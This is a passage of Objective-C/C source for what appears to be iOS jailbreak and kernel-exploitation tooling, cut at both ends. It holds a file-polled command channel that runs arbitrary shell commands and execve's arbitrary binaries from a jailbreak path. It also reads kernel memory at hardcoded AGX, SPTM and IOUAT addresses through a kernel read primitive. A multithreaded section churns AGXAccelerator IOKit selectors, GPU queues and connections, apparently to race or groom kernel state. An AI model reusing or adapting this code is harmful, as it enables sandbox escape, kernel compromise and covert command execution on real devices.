                            char msg[2300] = {0};
                            snprintf(msg, sizeof(msg), "UNLINK %s rc=%d errno=%d\n", a1, rc, errno);
                            ProbeHelperAppendFile(resultPath, msg);
                        } else if (strcmp(cmd, "STAT") == 0 && a1) {
                            struct stat st;
                            errno = 0;
                            int rc = lstat(a1, &st);
                            char msg[2300] = {0};
                            if (rc == 0) snprintf(msg, sizeof(msg), "STAT %s rc=0 mode=%o uid=%u gid=%u size=%lld\n", a1, st.st_mode & 07777, st.st_uid, st.st_gid, (long long)st.st_size);
                            else snprintf(msg, sizeof(msg), "STAT %s rc=%d errno=%d\n", a1, rc, errno);
                            ProbeHelperAppendFile(resultPath, msg);
                        } else {
                            char msg[2300] = {0};
                            snprintf(msg, sizeof(msg), "ROOTCMD_UNKNOWN %s\n", line);
                            ProbeHelperAppendFile(resultPath, msg);
                        }
                    }
                }
            }
            char goPath[1200] = {0};
            snprintf(goPath, sizeof(goPath), "%s/sbx-go.txt", docsDir);
            if (access(goPath, F_OK) == 0) {
                unlink(goPath);
                char outPath[1200] = {0}, subReport[4096] = {0};
                size_t subLen = 0;
                ProbeHelperAppend(subReport, sizeof(subReport), &subLen, "--- GO %d ---\n", iter);
                snprintf(outPath, sizeof(outPath), "%s/exec_dash_go.txt", docsDir);
                char* const dashArgv[] = { "/var/jb/usr/bin/dash", "-c", "id; /var/jb/usr/bin/dpkg --version; /var/jb/usr/bin/apt-get --version", NULL };
                ProbeExecTest("go-dash", "/var/jb/usr/bin/dash", dashArgv, outPath, subReport, sizeof(subReport), &subLen);
                char holdSelfPath[1024] = {0};
                uint32_t holdSelfPathSize = sizeof(holdSelfPath);
                if (_NSGetExecutablePath(holdSelfPath, &holdSelfPathSize) == 0) {
                    char* holdSlash = strrchr(holdSelfPath, '/');
                    if (holdSlash) {
                        *holdSlash = '\0';
                        char preExe[1300] = {0}, goDpkg[1300] = {0}, goApt[1300] = {0}, goDashB[1300] = {0};
                        snprintf(preExe, sizeof(preExe), "%s/dash-pre", holdSelfPath);
                        snprintf(goDashB, sizeof(goDashB), "%s/dash", holdSelfPath);
                        snprintf(goDpkg, sizeof(goDpkg), "%s/dpkg", holdSelfPath);
                        snprintf(goApt, sizeof(goApt), "%s/apt-get", holdSelfPath);
                        snprintf(outPath, sizeof(outPath), "%s/exec_dashpre_go.txt", docsDir);
                        char* const preArgv[] = { preExe, "-c", "id", NULL };
                        ProbeExecTest("go-dashpre", preExe, preArgv, outPath, subReport, sizeof(subReport), &subLen);
                        snprintf(outPath, sizeof(outPath), "%s/exec_dashbundle_go.txt", docsDir);
                        char* const bundleDashArgv[] = { goDashB, "-c", "id", NULL };
                        ProbeExecTest("go-dashbundle", goDashB, bundleDashArgv, outPath, subReport, sizeof(subReport), &subLen);
                        snprintf(outPath, sizeof(outPath), "%s/exec_dpkgbundle_go.txt", docsDir);
                        char* const bundleDpkgArgv[] = { goDpkg, "--version", NULL };
                        ProbeExecTest("go-dpkgbundle", goDpkg, bundleDpkgArgv, outPath, subReport, sizeof(subReport), &subLen);
                        snprintf(outPath, sizeof(outPath), "%s/exec_aptbundle_go.txt", docsDir);
                        char* const bundleAptArgv[] = { goApt, "--version", NULL };
                        ProbeExecTest("go-aptbundle", goApt, bundleAptArgv, outPath, subReport, sizeof(subReport), &subLen);
                    }
                }
                snprintf(outPath, sizeof(outPath), "%s/exec_id_go.txt", docsDir);
                char* const idArgv[] = { "/var/jb/usr/bin/id", NULL };
                ProbeExecTest("go-id", "/var/jb/usr/bin/id", idArgv, outPath, subReport, sizeof(subReport), &subLen);
                ProbeHelperAppendFile(resultPath, subReport);
            }
            char cmdPath[1200] = {0};
            snprintf(cmdPath, sizeof(cmdPath), "%s/sbx-shell-cmd.txt", docsDir);
            if (access(cmdPath, F_OK) == 0) {
                char cmd[2048] = {0};
                ssize_t cmdLen = ProbeHelperReadSmallFile(cmdPath, cmd, sizeof(cmd) - 1);
                unlink(cmdPath);
                if (cmdLen > 0) {
                    while (cmdLen > 0 && (cmd[cmdLen - 1] == '\n' || cmd[cmdLen - 1] == '\r' || cmd[cmdLen - 1] == ' ')) cmd[--cmdLen] = '\0';
                    char outPath[1200] = {0}, subReport[4096] = {0};
                    size_t subLen = 0;
                    ProbeHelperAppend(subReport, sizeof(subReport), &subLen, "--- SHELL %d: %s ---\n", iter, cmd);
                    snprintf(outPath, sizeof(outPath), "%s/sbx-shell-out.txt", docsDir);
                    char* const shArgv[] = { "/var/jb/usr/bin/dash", "-c", cmd, NULL };
                    ProbeExecTest("shell", "/var/jb/usr/bin/dash", shArgv, outPath, subReport, sizeof(subReport), &subLen);
                    char outHead[1500] = {0};
                    if (ProbeHelperReadSmallFile(outPath, outHead, sizeof(outHead) - 1) > 0) {
                        ProbeHelperAppend(subReport, sizeof(subReport), &subLen, "out: %s\n", outHead);
                    }
                    ProbeHelperAppendFile(resultPath, subReport);
                }
            }
            char sbinitPath[1200] = {0};
            snprintf(sbinitPath, sizeof(sbinitPath), "%s/sbx-sandbox-init.txt", docsDir);
            if (access(sbinitPath, F_OK) == 0) {
                char prof[128] = {0};
                ssize_t plen = ProbeHelperReadSmallFile(sbinitPath, prof, sizeof(prof) - 1);
                unlink(sbinitPath);
                if (plen > 0) {
                    while (plen > 0 && (prof[plen - 1] == '\n' || prof[plen - 1] == '\r' || prof[plen - 1] == ' ')) prof[--plen] = '\0';
                    typedef int (*SandboxInitFn)(const char*, uint64_t, char**);
                    SandboxInitFn sfn = (SandboxInitFn)(uintptr_t)dlsym(RTLD_DEFAULT, "sandbox_init");
                    char* serr = NULL;
                    int sret = sfn ? sfn(prof, 0, &serr) : -999;
                    char srep[512] = {0};
                    snprintf(srep, sizeof(srep), "SANDBOX_INIT profile=%s fn=%d ret=%d err=%s\n", prof, sfn != NULL, sret, serr ? serr : "(null)");
                    ProbeHelperAppendFile(resultPath, srep);
                }
            }
            char execvePath[1200] = {0};
            snprintf(execvePath, sizeof(execvePath), "%s/sbx-execve.txt", docsDir);
            if (access(execvePath, F_OK) == 0) {
                char ebuf[2048] = {0};
                ssize_t elen = ProbeHelperReadSmallFile(execvePath, ebuf, sizeof(ebuf) - 1);
                unlink(execvePath);
                if (elen > 0) {
                    char* args[16] = {0};
                    int eargc = 0;
                    char* save = NULL;
                    for (char* tok = strtok_r(ebuf, "\r\n", &save); tok && eargc < 15; tok = strtok_r(NULL, "\r\n", &save)) args[eargc++] = tok;
                    if (eargc > 0) {
                        char eout[1200] = {0};
                        snprintf(eout, sizeof(eout), "%s/sbx-execve-out.txt", docsDir);
                        int efd = open(eout, O_WRONLY | O_CREAT | O_TRUNC, 0644);
                        if (efd >= 0) { dup2(efd, STDOUT_FILENO); dup2(efd, STDERR_FILENO); close(efd); }
                        char att[1500] = {0};
                        snprintf(att, sizeof(att), "EXECVE path=%s argc=%d\n", args[0], eargc);
                        ProbeHelperAppendFile(resultPath, att);
                        execve(args[0], args, environ);
                        int eerr = errno;
                        char eres[1600] = {0};
                        snprintf(eres, sizeof(eres), "EXECVE_FAIL path=%s errno=%d\n", args[0], eerr);
                        ProbeHelperAppendFile(resultPath, eres);
                    }
                }
            }
            char bridgeCfgPath[1200] = {0};
            snprintf(bridgeCfgPath, sizeof(bridgeCfgPath), "%s/bridge-dir.txt", docsDir);
            if (access(bridgeCfgPath, F_OK) == 0) {
                char bridgeDir[1024] = {0};
                ssize_t bdLen = ProbeHelperReadSmallFile(bridgeCfgPath, bridgeDir, sizeof(bridgeDir) - 1);
                if (bdLen > 0) {
                    while (bdLen > 0 && (bridgeDir[bdLen - 1] == '\n' || bridgeDir[bdLen - 1] == '\r' || bridgeDir[bdLen - 1] == ' ' || bridgeDir[bdLen - 1] == '\t')) bridgeDir[--bdLen] = '\0';
                    if (bridgeDir[0]) {
                        char reqPath[1400] = {0}, resPath[1400] = {0}, tmpPath[1400] = {0};
                        snprintf(reqPath, sizeof(reqPath), "%s/jb-request.txt", bridgeDir);
                        snprintf(resPath, sizeof(resPath), "%s/jb-result.txt", bridgeDir);
                        snprintf(tmpPath, sizeof(tmpPath), "%s/jb-result.tmp", bridgeDir);
                        if (access(reqPath, F_OK) == 0) {
                            char req[4096] = {0};
                            ssize_t reqLen = ProbeHelperReadSmallFile(reqPath, req, sizeof(req) - 1);
                            unlink(reqPath);
                            if (reqLen > 0) {
                                while (reqLen > 0 && (req[reqLen - 1] == '\n' || req[reqLen - 1] == '\r' || req[reqLen - 1] == ' ' || req[reqLen - 1] == '\t')) req[--reqLen] = '\0';
                                char* resp = (char*)calloc(1, 65536);
                                if (resp) {
                                    size_t respLen = 0;
                                    if (strcmp(req, "APPS") == 0) {
                                        ProbeBridgeListApps(resp, 65536, &respLen);
                                    } else if (strcmp(req, "PROCS") == 0) {
                                        ProbeBridgeListProcs(resp, 65536, &respLen);
                                    } else {
                                        ProbeHelperAppend(resp, 65536, &respLen, "ERR unknown bridge command\n");
                                    }
                                    int rfd = open(tmpPath, O_WRONLY | O_CREAT | O_TRUNC, 0644);
                                    if (rfd >= 0) {
                                        ssize_t written = 0;
                                        while ((size_t)written < respLen) {
                                            ssize_t w = write(rfd, resp + written, respLen - (size_t)written);
                                            if (w <= 0) break;
                                            written += w;
                                        }
                                        close(rfd);
                                        chmod(tmpPath, 0644);
                                        rename(tmpPath, resPath);
                                    }
                                    free(resp);
                                }
                            }
                        }
                    }
                }
            }
            usleep(100000);
        }
    }
    _exit(0);
}

static void DemoLog(NSString* line) {
    NSLog(@"[Demo] %@", line);
    static NSLock* logLock = nil;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{ logLock = [NSLock new]; });
    [logLock lock];
    @try {
        NSString* docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        if (docs.length) {
            NSString* file = [docs stringByAppendingPathComponent:@"remotecall-log.txt"];
            NSFileManager* fm = [NSFileManager defaultManager];
            if (![fm fileExistsAtPath:file]) [fm createFileAtPath:file contents:nil attributes:nil];
            NSFileHandle* fh = [NSFileHandle fileHandleForWritingAtPath:file];
            if (fh) {
                [fh seekToEndOfFile];
                NSString* text = [NSString stringWithFormat:@"%@\n", line ?: @""];
                [fh writeData:[text dataUsingEncoding:NSUTF8StringEncoding]];
                [fh closeFile];
            }
        }
    } @catch (__unused NSException* e) { }
    [logLock unlock];
}

#pragma mark - Probe

static NSString* const kProbeFlagAddress = @"agx-uat-flag";
static const uint64_t kProbeAGXFlag = 0xfffffff00adb98c0ULL;
static const uint64_t kProbeAGXRegisterContextID = 0xfffffff0081f097cULL;
static const uint64_t kProbeSPTMHPointer = 0xfffffff0270921b8ULL;
static const uint64_t kProbeSPTMRemoveCtxID = 0xfffffff0270ac974ULL;

static NSString* ProbeHexBytes(const uint8_t* bytes, size_t count) {
    NSMutableString* text = [NSMutableString string];
    for (size_t i = 0; i < count; ++i) [text appendFormat:@"%02x", bytes[i]];
    return text;
}

static NSString* ProbeCounterText(const char* name) {
    uint64_t value = 0;
    size_t size = sizeof(value);
    int rc = sysctlbyname(name, &value, &size, NULL, 0);
    if (rc != 0) return [NSString stringWithFormat:@"%s=ERR(%d,size=%zu)", name, errno, size];
    return [NSString stringWithFormat:@"%s=%llu/%#llx", name, (unsigned long long)value, (unsigned long long)value];
}

static NSString* ProbeCountersSummary(void) {
    static const char* names[] = {
        "kern.sptm.event_counters.RETYPES",
        "kern.sptm.event_counters.SWWA_TLBI_ASID",
        "kern.sptm.event_counters.SWWA_TLBI_ALL",
        "kern.sptm.event_counters.UAT_UNMAP_PROCESSED",
        "kern.sptm.event_counters.UAT_UNMAP_MARKED",
        "kern.sptm.event_counters.UAT_UNMAP_UNMARKED",
    };
    NSMutableArray<NSString*>* parts = [NSMutableArray array];
    for (size_t i = 0; i < sizeof(names) / sizeof(names[0]); ++i) {
        NSString* text = ProbeCounterText(names[i]);
        [parts addObject:[text stringByReplacingOccurrencesOfString:@"kern.sptm.event_counters." withString:@""]];
    }
    return [parts componentsJoinedByString:@" "];
}

static NSString* ProbeRead(NSString* label, uint64_t unslid, uint64_t slide, size_t length) {
    uint64_t address = unslid + slide;
    uint8_t bytes[32] = {0};
    if (length > sizeof(bytes)) length = sizeof(bytes);
    int status = krw_kreadbuf(address, bytes, length);
    if (status != KRWStatusOK) {
        return [NSString stringWithFormat:@"READ %@ @%#llx FAILED status=%d err=%@", label, address, status, krw_last_error()];
    }
    NSString* text = [NSString stringWithFormat:@"READ %@ @%#llx = %@", label, address, ProbeHexBytes(bytes, length)];
    if (length >= 8) {
        uint64_t word = 0;
        memcpy(&word, bytes, sizeof(word));
        text = [text stringByAppendingFormat:@" (u64 %#llx)", word];
    }
    return text;
}

static void ProbeMetalWorkload(NSString* tag, id<MTLDevice> device, void (^add)(NSString*)) {
    @autoreleasepool {
        id<MTLCommandQueue> queue = [device newCommandQueue];
        add([NSString stringWithFormat:@"%@ queue=%p", tag, (__bridge void*)queue]);
        id<MTLBuffer> source = [device newBufferWithLength:(1u << 20) options:MTLResourceStorageModeShared];
        id<MTLBuffer> dest = [device newBufferWithLength:(1u << 20) options:MTLResourceStorageModeShared];
        if (source.contents) memset(source.contents, 0x5a, 1u << 20);
        id<MTLCommandBuffer> commandBuffer = [queue commandBuffer];
        id<MTLBlitCommandEncoder> blit = [commandBuffer blitCommandEncoder];
        [blit copyFromBuffer:source sourceOffset:0 toBuffer:dest destinationOffset:0 size:(1u << 20)];
        [blit endEncoding];
        [commandBuffer commit];
        [commandBuffer waitUntilCompleted];
        uint8_t first = dest.contents ? ((const uint8_t*)dest.contents)[0] : 0;
        add([NSString stringWithFormat:@"%@ blit status=%ld first=%02x", tag, (long)commandBuffer.status, first]);
    }
}

static NSString* ProbeReportPath(void) {
    NSURL* documents = [NSFileManager.defaultManager URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask].firstObject;
    return documents ? [documents URLByAppendingPathComponent:@"probe-report.txt"].path : nil;
}

static void ProbeReportReset(void) {
    NSString* path = ProbeReportPath();
    if (path) [@"" writeToFile:path atomically:YES encoding:NSUTF8StringEncoding error:nil];
}

static void ProbeReportAppend(NSString* line) {
    NSString* path = ProbeReportPath();
    if (!path) return;
    NSFileHandle* handle = [NSFileHandle fileHandleForWritingAtPath:path];
    if (!handle) return;
    @try {
        [handle seekToEndOfFile];
        [handle writeData:[[line stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding]];
        [handle synchronizeFile];
    } @catch (NSException* exception) {
        (void)exception;
    }
    [handle closeFile];
}

#pragma mark - IOUAT telemetry + AGXAccelerator churn (probe v3)

static const uint64_t kProbeIOUATGlobals = 0xfffffff00ad6a510ULL;  /* u32 mode, u64 bootstrap, u32 debug, pad, ... */
static const uint64_t kProbeIOUATDebug = 0xfffffff00ad6a520ULL;    /* iouat_debug: bit0 map/unmap logs, bit1 ctxid/commit logs */
static const uint64_t kProbeIOUATRegions = 0xfffffff00ad2c170ULL;  /* lock, shared, l2, ttbat, handoff pointers */
static const uint64_t kProbeIOUATSharedPtr = 0xfffffff00ad2c178ULL;
static const uint64_t kProbeIOUATL2Ptr = 0xfffffff00ad2c180ULL;
static const uint64_t kProbeIOUATTtbatPtr = 0xfffffff00ad2c188ULL;
static const uint64_t kProbeIOUATHandoffPtr = 0xfffffff00ad2c190ULL;

typedef CFMutableDictionaryRef (*ProbeSvcMatchingFn)(const char*);
typedef mach_port_t (*ProbeGetMatchingFn)(mach_port_t, CFTypeRef);
typedef kern_return_t (*ProbeSvcOpenFn)(mach_port_t, task_port_t, uint32_t, mach_port_t*);
typedef kern_return_t (*ProbeCallMethodFn)(mach_port_t, uint32_t, const uint64_t*, uint32_t,
                                           const void*, size_t, uint64_t*, uint32_t*, void*, size_t*);
typedef kern_return_t (*ProbeSvcCloseFn)(mach_port_t);
typedef kern_return_t (*ProbeObjRelFn)(mach_port_t);

typedef struct {
    volatile int stop;
    volatile uint64_t qCreate, qDel, qFail, rCreate, rDel, rFail, gpuCommits, connOpen, connClose, connFail;
    volatile uint32_t queueInSz;
    mach_port_t svc;
    mach_port_t ctrl;
    mach_port_t conns[8];
    int nConns;
    ProbeCallMethodFn callMethod;
    ProbeSvcOpenFn svcOpen;
    ProbeSvcCloseFn svcClose;
    ProbeObjRelFn objRel;
    void* poolPtr;
    void* queuesPtr;
    void* psoPtr;
} ProbeChurnState;

typedef struct {
    ProbeChurnState* st;
    mach_port_t conn;
    int role; /* 0 resource churn, 1 queue churn, 2 Metal compute, 3 connection open/close churn */
    uint32_t seed;
} ProbeWorkerArg;

static BOOL ProbeReadU64(uint64_t address, uint64_t* out) {
    uint64_t value = 0;
    if (krw_kreadbuf(address, &value, sizeof(value)) != KRWStatusOK) return NO;
    *out = value;
    return YES;
}

static void ProbeDumpSlice(NSString* name, uint64_t base, uint64_t off, size_t len, void (^add)(NSString*)) {
    if (!base) {
        add([NSString stringWithFormat:@"READ %@+%#llx base=NULL", name, (unsigned long long)off]);
        return;
    }
    uint8_t bytes[32] = {0};
    if (len > sizeof(bytes)) len = sizeof(bytes);
    uint64_t address = base + off;
    if (krw_kreadbuf(address, bytes, len) != KRWStatusOK) {
        add([NSString stringWithFormat:@"READ %@+%#llx @%#llx FAILED err=%@", name, (unsigned long long)off,
             (unsigned long long)address, krw_last_error()]);
        return;
    }
    add([NSString stringWithFormat:@"READ %@+%#llx @%#llx = %@", name, (unsigned long long)off,
         (unsigned long long)address, ProbeHexBytes(bytes, len)]);
}

static void ProbeRegionDump(NSString* name, uint64_t base, void (^add)(NSString*)) {
    if (!base) {
        add([NSString stringWithFormat:@"region %@ = NULL", name]);
        return;
    }
    ProbeDumpSlice(name, base, 0x00, 0x20, add);
    ProbeDumpSlice(name, base, 0x60, 0x30, add);
    ProbeDumpSlice(name, base, 0x130, 0x20, add);
    ProbeDumpSlice(name, base, 0x630, 0x30, add);
}

static void ProbeRegionSample(NSString* name, uint64_t base, uint64_t tms, void (^add)(NSString*)) {
    if (!base) return;
    uint8_t h[0x20] = {0}, m[0x30] = {0}, t[0x30] = {0};
    if (krw_kreadbuf(base, h, sizeof(h)) != KRWStatusOK) {
        add([NSString stringWithFormat:@"SAMPLE %@ t=%llums read-fail err=%@", name, (unsigned long long)tms, krw_last_error()]);
        return;
    }
    krw_kreadbuf(base + 0x60, m, sizeof(m));
    krw_kreadbuf(base + 0x630, t, sizeof(t));
    uint64_t q0 = 0, q60 = 0;
    uint32_t active = 0, q80 = 0;
    memcpy(&q0, h, 8);
    memcpy(&active, h + 0x18, 4);
    memcpy(&q60, m, 8);
    memcpy(&q80, m + 0x20, 4);
    add([NSString stringWithFormat:@"SAMPLE %@ t=%llums q0=%#llx active=%#x q60=%#llx q80=%#x powered=%u gate=%u",
         name, (unsigned long long)tms, (unsigned long long)q0, active, (unsigned long long)q60, q80,
         (unsigned)t[8], (unsigned)t[0x18]]);
}

static long ProbeMetalSubmitOnce(id<MTLCommandQueue> q, id<MTLBuffer> buf, id<MTLComputePipelineState> pso) {
    @autoreleasepool {
        id<MTLCommandBuffer> cb = [q commandBuffer];
        if (!cb) return -1;
        id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
        if (enc) {
            [enc setComputePipelineState:pso];
            [enc setBuffer:buf offset:0 atIndex:0];
            [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(64, 1, 1)];
            [enc endEncoding];
        }
        [cb commit];
        [cb waitUntilCompleted];
        return (long)cb.status;
    }
}

static void* ProbeChurnWorker(void* arg) {
    ProbeWorkerArg* wa = (ProbeWorkerArg*)arg;
    ProbeChurnState* st = wa->st;
    @autoreleasepool {
        if (wa->role == 2) {
            NSArray<id<MTLCommandQueue>>* queues = (__bridge NSArray<id<MTLCommandQueue>>*)st->queuesPtr;
            NSArray<id<MTLBuffer>>* pool = (__bridge NSArray<id<MTLBuffer>>*)st->poolPtr;
            id<MTLComputePipelineState> pso = (__bridge id<MTLComputePipelineState>)st->psoPtr;
            if (queues.count == 0 || pool.count == 0 || !pso) return NULL;
            id<MTLCommandQueue> q = queues[wa->seed % queues.count];
            uint64_t it = wa->seed * 31;
            while (!__atomic_load_n(&st->stop, __ATOMIC_RELAXED)) {
                @autoreleasepool {
                    id<MTLBuffer> buf = pool[it % pool.count];
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    if (!cb) { usleep(200); continue; }
                    id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
                    if (enc) {
                        [enc setComputePipelineState:pso];
                        [enc setBuffer:buf offset:0 atIndex:0];
                        [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(64, 1, 1)];
                        [enc endEncoding];
                    }
                    [cb commit];
                    [cb waitUntilCompleted];
                    ++it;
                    __sync_fetch_and_add(&st->gpuCommits, 1);
                }
            }
        } else if (wa->role == 1) {
            uint8_t qIn[0x410];
            memset(qIn, 0, sizeof(qIn));
            uint8_t outB[16];
            uint32_t qSz = st->queueInSz;
            while (!__atomic_load_n(&st->stop, __ATOMIC_RELAXED)) {
                memset(outB, 0, sizeof(outB));
                size_t osz = 16;
                kern_return_t kr = st->callMethod(wa->conn, 6, NULL, 0, qIn, qSz, NULL, NULL, outB, &osz);
                if (kr == KERN_SUCCESS) {
                    uint64_t qid = 0;
                    memcpy(&qid, outB, 8);
                    uint64_t din[1] = {(uint32_t)qid};
                    __sync_fetch_and_add(&st->qCreate, 1);
                    st->callMethod(wa->conn, 7, din, 1, NULL, 0, NULL, NULL, NULL, NULL);
                    __sync_fetch_and_add(&st->qDel, 1);
                } else {
                    __sync_fetch_and_add(&st->qFail, 1);
                }
            }
        } else if (wa->role == 3) {
            uint8_t qIn[0x410];
            memset(qIn, 0, sizeof(qIn));
            uint8_t outB[16];
            while (!__atomic_load_n(&st->stop, __ATOMIC_RELAXED)) {
                mach_port_t c = MACH_PORT_NULL;
                kern_return_t kr = st->svcOpen(st->svc, mach_task_self(), 1, &c);
                if (kr != KERN_SUCCESS || !c) {
                    __sync_fetch_and_add(&st->connFail, 1);
                    usleep(200);
                    continue;
                }
                __sync_fetch_and_add(&st->connOpen, 1);
                if (st->queueInSz) {
                    memset(outB, 0, sizeof(outB));
                    size_t osz = 16;
                    kern_return_t qkr = st->callMethod(c, 6, NULL, 0, qIn, st->queueInSz, NULL, NULL, outB, &osz);
                    if (qkr == KERN_SUCCESS) {
                        uint64_t qid = 0;
                        memcpy(&qid, outB, 8);
                        uint64_t din[1] = {(uint32_t)qid};
                        st->callMethod(c, 7, din, 1, NULL, 0, NULL, NULL, NULL, NULL);
                    }
                }
                st->svcClose(c);
                __sync_fetch_and_add(&st->connClose, 1);
                usleep(1000);
            }
        } else {
            uint8_t rIn[0x100];
            memset(rIn, 0, sizeof(rIn));
            uint64_t sz72 = 0x4000;
            memcpy(rIn + 72, &sz72, 8);
            uint8_t outB[0x1000];
            while (!__atomic_load_n(&st->stop, __ATOMIC_RELAXED)) {
                memset(outB, 0, sizeof(outB));
                size_t osz = sizeof(outB);
                kern_return_t kr = st->callMethod(wa->conn, 8, NULL, 0, rIn, sizeof(rIn), NULL, NULL, outB, &osz);
                if (kr == KERN_SUCCESS) {
                    uint32_t rid = 0;
                    memcpy(&rid, outB + 36, 4);
                    if (rid) {
                        __sync_fetch_and_add(&st->rCreate, 1);
                        uint64_t din[1] = {rid};
                        st->callMethod(wa->conn, 9, din, 1, NULL, 0, NULL, NULL, NULL, NULL);
                        __sync_fetch_and_add(&st->rDel, 1);
                    }
                } else {
                    __sync_fetch_and_add(&st->rFail, 1);
                }
            }
        }
    }
    return NULL;
}

static BOOL ProbeChurnStart(ProbeChurnState* st, void (^add)(NSString*)) {
    memset(st, 0, sizeof(*st));
    void* ioKit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW);
    if (!ioKit) {
        add(@"churn: dlopen IOKit failed");
        return NO;
    }
    ProbeSvcMatchingFn svcMatching = (ProbeSvcMatchingFn)dlsym(ioKit, "IOServiceMatching");
    ProbeGetMatchingFn getMatching = (ProbeGetMatchingFn)dlsym(ioKit, "IOServiceGetMatchingService");
    st->svcOpen = (ProbeSvcOpenFn)dlsym(ioKit, "IOServiceOpen");
    st->callMethod = (ProbeCallMethodFn)dlsym(ioKit, "IOConnectCallMethod");
    st->svcClose = (ProbeSvcCloseFn)dlsym(ioKit, "IOServiceClose");
    st->objRel = (ProbeObjRelFn)dlsym(ioKit, "IOObjectRelease");
    if (!svcMatching || !getMatching || !st->svcOpen || !st->callMethod || !st->svcClose || !st->objRel) {
        add(@"churn: IOKit symbols missing");
        return NO;
    }
    CFMutableDictionaryRef md = svcMatching("AGXAccelerator");
    mach_port_t svc = md ? getMatching(MACH_PORT_NULL, md) : 0;
    if (!svc) {
        md = svcMatching("AGXAcceleratorG15P_B0");
        svc = md ? getMatching(MACH_PORT_NULL, md) : 0;
    }
    add([NSString stringWithFormat:@"churn: AGXAccelerator svc=%u", (unsigned)svc]);
    if (!svc) return NO;
    st->svc = svc;
    mach_port_t ctrl = MACH_PORT_NULL;
    if (st->svcOpen(svc, mach_task_self(), 1, &ctrl) != KERN_SUCCESS || !ctrl) {
        add(@"churn: IOServiceOpen ct=1 failed");
        return NO;
    }
    st->ctrl = ctrl;
    uint8_t o8[32] = {0};
    size_t os8 = 8;
    kern_return_t k3 = st->callMethod(ctrl, 3, NULL, 0, NULL, 0, NULL, NULL, o8, &os8);
    os8 = 16;
    kern_return_t k5 = st->callMethod(ctrl, 5, NULL, 0, NULL, 0, NULL, NULL, o8, &os8);
    add([NSString stringWithFormat:@"churn: sanity sel3=0x%x sel5=0x%x", (unsigned)k3, (unsigned)k5]);

    uint32_t queueInSz = 0;
    uint8_t qBuf[0x1000] = {0}, qOut[16] = {0};
    for (uint32_t sz = 0x408; sz <= 0x800; sz += 8) {
        size_t osz = 16;
        kern_return_t kr = st->callMethod(ctrl, 6, NULL, 0, qBuf, sz, NULL, NULL, qOut, &osz);
        if (kr != (kern_return_t)0xe00002c2u) {
            add([NSString stringWithFormat:@"churn: sel6 size=0x%x kr=0x%x", sz, (unsigned)kr]);
            if (kr == KERN_SUCCESS) {
                uint64_t qid = 0;
                memcpy(&qid, qOut, 8);
                uint64_t din[1] = {(uint32_t)qid};
                kern_return_t dkr = st->callMethod(ctrl, 7, din, 1, NULL, 0, NULL, NULL, NULL, NULL);
                add([NSString stringWithFormat:@"churn: sel7 kr=0x%x", (unsigned)dkr]);
            }
            queueInSz = sz;
            break;
        }
    }
    st->queueInSz = queueInSz;
    add([NSString stringWithFormat:@"churn: queueInSz=0x%x", queueInSz]);
    if (queueInSz) {
        for (int i = 0; i < 8; ++i) {
            mach_port_t c = MACH_PORT_NULL;
            if (st->svcOpen(svc, mach_task_self(), 1, &c) != KERN_SUCCESS || !c) break;
            st->conns[st->nConns++] = c;
        }
        add([NSString stringWithFormat:@"churn: worker conns=%d", st->nConns]);
    }

    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        NSMutableArray<id<MTLCommandQueue>>* qs = [NSMutableArray arrayWithCapacity:4];
        NSMutableArray<id<MTLBuffer>>* pool = [NSMutableArray arrayWithCapacity:32];
        id<MTLComputePipelineState> pso = nil;
        if (dev) {
            for (int i = 0; i < 4; ++i) {
                id<MTLCommandQueue> q = [dev newCommandQueue];
                if (q) [qs addObject:q];
            }
            for (int i = 0; i < 32; ++i) {
                id<MTLBuffer> b = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModePrivate];
                if (b) [pool addObject:b];
            }
            NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                             "kernel void k(device uint *b [[buffer(0)]], uint i [[thread_position_in_grid]]) { b[i] = b[i] + 1; }\n";
            NSError* err = nil;
            id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
            if (lib) {
                id<MTLFunction> fn = [lib newFunctionWithName:@"k"];
                if (fn) pso = [dev newComputePipelineStateWithFunction:fn error:nil];
            }
        }
        st->poolPtr = (__bridge_retained void*)[pool copy];
        st->queuesPtr = (__bridge_retained void*)[qs copy];
        st->psoPtr = pso ? (__bridge_retained void*)pso : NULL;
        add([NSString stringWithFormat:@"churn: metal dev=%d queues=%lu pool=%lu pso=%d", dev != nil,
             (unsigned long)qs.count, (unsigned long)pool.count, pso != nil]);
    }
    return YES;
}

static void ProbeChurnStop(ProbeChurnState* st) {
    if (st->poolPtr) { CFRelease(st->poolPtr); st->poolPtr = NULL; }
    if (st->queuesPtr) { CFRelease(st->queuesPtr); st->queuesPtr = NULL; }
    if (st->psoPtr) { CFRelease(st->psoPtr); st->psoPtr = NULL; }
    if (st->svcClose) {
        for (int i = 0; i < st->nConns; ++i) if (st->conns[i]) st->svcClose(st->conns[i]);
        if (st->ctrl) st->svcClose(st->ctrl);
    }
    if (st->svc && st->objRel) st->objRel(st->svc);
    st->svc = 0;
    st->ctrl = 0;
    st->nConns = 0;
}

static void ProbeChurnCalibration(ProbeChurnState* st, void (^add)(NSString*)) {
    if (!st->queueInSz) return;
    uint8_t qIn[0x410];
    memset(qIn, 0, sizeof(qIn));
    uint8_t outB[16];
    int made = 0, deleted = 0;
    for (int i = 0; i < 3; ++i) {
        memset(outB, 0, sizeof(outB));
        size_t osz = 16;
        kern_return_t kr = st->callMethod(st->ctrl, 6, NULL, 0, qIn, st->queueInSz, NULL, NULL, outB, &osz);
        if (kr == KERN_SUCCESS) {
            uint64_t qid = 0;
            memcpy(&qid, outB, 8);
            made++;
            uint64_t din[1] = {(uint32_t)qid};
            if (st->callMethod(st->ctrl, 7, din, 1, NULL, 0, NULL, NULL, NULL, NULL) == KERN_SUCCESS) deleted++;
        }
        usleep(150000);
    }
    int conns = 0, connQueues = 0;
